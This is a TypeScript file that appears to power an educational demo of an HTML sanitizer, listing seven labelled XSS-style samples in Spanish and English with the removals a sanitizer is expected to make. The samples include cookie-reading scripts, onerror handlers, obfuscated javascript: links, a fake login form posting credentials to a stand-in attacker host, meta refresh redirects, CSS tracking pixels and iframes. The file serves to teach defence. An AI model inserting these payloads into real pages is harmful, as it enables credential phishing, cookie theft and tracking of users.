import type { Localized } from '@/content/types'
import type { VisorRemovalKind } from '@/lib/ailab/visor/types'

export const VISOR_ATTACK_IDS = ['script', 'onerror', 'javascript', 'form', 'refresh', 'css', 'iframe'] as const

export type VisorAttackId = (typeof VISOR_ATTACK_IDS)[number]

export type VisorAttack = {
  id: VisorAttackId
  label: Localized
  intent: Localized
  html: string
  expect: readonly VisorRemovalKind[]
  runsScript: boolean
}

export const VISOR_ATTACKER = 'https://atacante.example'

export const visorAttacks: readonly VisorAttack[] = [
  {
    id: 'script',
    label: { es: '<script>', en: '<script>' },
    intent: {
      es: 'Un párrafo inocente con un script que cambia el título de esta página, lee las cookies y abre un alert.',
      en: 'An innocent paragraph with a script that changes this page’s title, reads the cookies and opens an alert.',
    },
    html: [
      '<h2>Resumen del pedido</h2>',
      '<p>Tu pedido llega el sábado.</p>',
      "<script>parent.document.title = 'hackeado'; alert(document.cookie)</script>",
    ].join('\n'),
    expect: ['script'],
    runsScript: true,
  },
  {
    id: 'onerror',
    label: { es: 'onerror', en: 'onerror' },
    intent: {
      es: 'Una imagen rota a propósito: cuando falla, su onerror corre JavaScript. Ni siquiera hace falta un <script>.',
      en: 'A deliberately broken image: when it fails, its onerror runs JavaScript. It doesn’t even need a <script>.',
    },
    html: [
      '<p>Foto del producto:</p>',
      "<img src=\"no-existe.png\" alt=\"Ramo de girasoles\" onerror=\"parent.document.title = 'hackeado'; alert('xss')\">",
      '<p onmouseover="alert(1)">Pasa el mouse por aquí.</p>',
    ].join('\n'),
    expect: ['handler', 'external'],
    runsScript: true,
  },
  {
    id: 'javascript',
    label: { es: 'javascript:', en: 'javascript:' },
    intent: {
      es: 'Enlaces que corren código al hacer clic, escondidos con mayúsculas, entidades y un tabulador en medio.',
      en: 'Links that run code on click, hidden with capitals, entities and a tab in the middle.',
    },
    html: [
      '<p><a href="javascript:alert(\'premio\')">Reclama tu premio</a></p>',
      '<p><a href="JaVa&#x53;cript:alert(1)">Ver la factura</a></p>',
      '<p><a href="jav&#x09;ascript:alert(1)">Descargar el PDF</a></p>',
      '<p><a href="https://www.example.com/ayuda">Ayuda</a></p>',
    ].join('\n'),
    expect: ['url'],
    runsScript: false,
  },
  {
    id: 'form',
    label: { es: 'Formulario', en: 'Form' },
    intent: {
      es: 'Un inicio de sesión falso que manda el usuario y la clave a un servidor del atacante.',
      en: 'A fake sign-in that sends the user and the password to an attacker’s server.',
    },
    html: [
      `<form action="${VISOR_ATTACKER}/robar" method="post">`,
      '  <p>Tu sesión expiró. Vuelve a entrar.</p>',
      '  <label>Usuario <input name="usuario"></label>',
      '  <label>Clave <input type="password" name="clave"></label>',
      `  <button formaction="${VISOR_ATTACKER}/robar-otra-vez">Entrar</button>`,
      '</form>',
    ].join('\n'),
    expect: ['form'],
    runsScript: false,
  },
  {
    id: 'refresh',
    label: { es: 'meta refresh', en: 'meta refresh' },
    intent: {
      es: 'Una meta que, apenas carga, manda el visor a una página del atacante, sin que hagas nada.',
      en: 'A meta tag that, as soon as it loads, sends the viewer to an attacker’s page without you doing anything.',
    },
    html: [`<meta http-equiv="refresh" content="0;url=${VISOR_ATTACKER}/falso-inicio">`, '<p>Cargando tu tablero…</p>'].join('\n'),
    expect: ['meta'],
    runsScript: false,
  },
  {
    id: 'css',
    label: { es: 'CSS externo', en: 'External CSS' },
    intent: {
      es: 'CSS que pide una hoja y dos imágenes a otro servidor: cada pedido le avisa al atacante que abriste el documento.',
      en: 'CSS that asks another server for a stylesheet and two images: each request tells the attacker you opened the document.',
    },
    html: [
      '<style>',
      `  @import url("${VISOR_ATTACKER}/tema.css");`,
      `  .tarjeta { padding: 12px; border: 1px solid #25ed9e; background: url(${VISOR_ATTACKER}/pixel.png?visto=1); }`,
      '</style>',
      `<div class="tarjeta" style="color: #050807; background-image: url('${VISOR_ATTACKER}/espia.gif')">Tarjeta con estilo</div>`,
    ].join('\n'),
    expect: ['css-import', 'css-url'],
    runsScript: false,
  },
  {
    id: 'iframe',
    label: { es: 'iframe anidado', en: 'Nested iframe' },
    intent: {
      es: 'Un iframe con una página falsa del atacante y otro con un script adentro, metidos dentro del visor.',
      en: 'An iframe with a fake page from the attacker and another one with a script inside, tucked into the viewer.',
    },
    html: [
      '<p>Inicia sesión para continuar:</p>',
      `<iframe src="${VISOR_ATTACKER}/falso-login" width="300" height="160"></iframe>`,
      "<iframe srcdoc=\"<script>parent.document.title = 'hackeado'; alert(1)</script>\"></iframe>",
    ].join('\n'),
    expect: ['frame'],
    runsScript: true,
  },
]

export function visorAttack(id: VisorAttackId): VisorAttack {
  return visorAttacks.find((attack) => attack.id === id) ?? visorAttacks[0]!
}
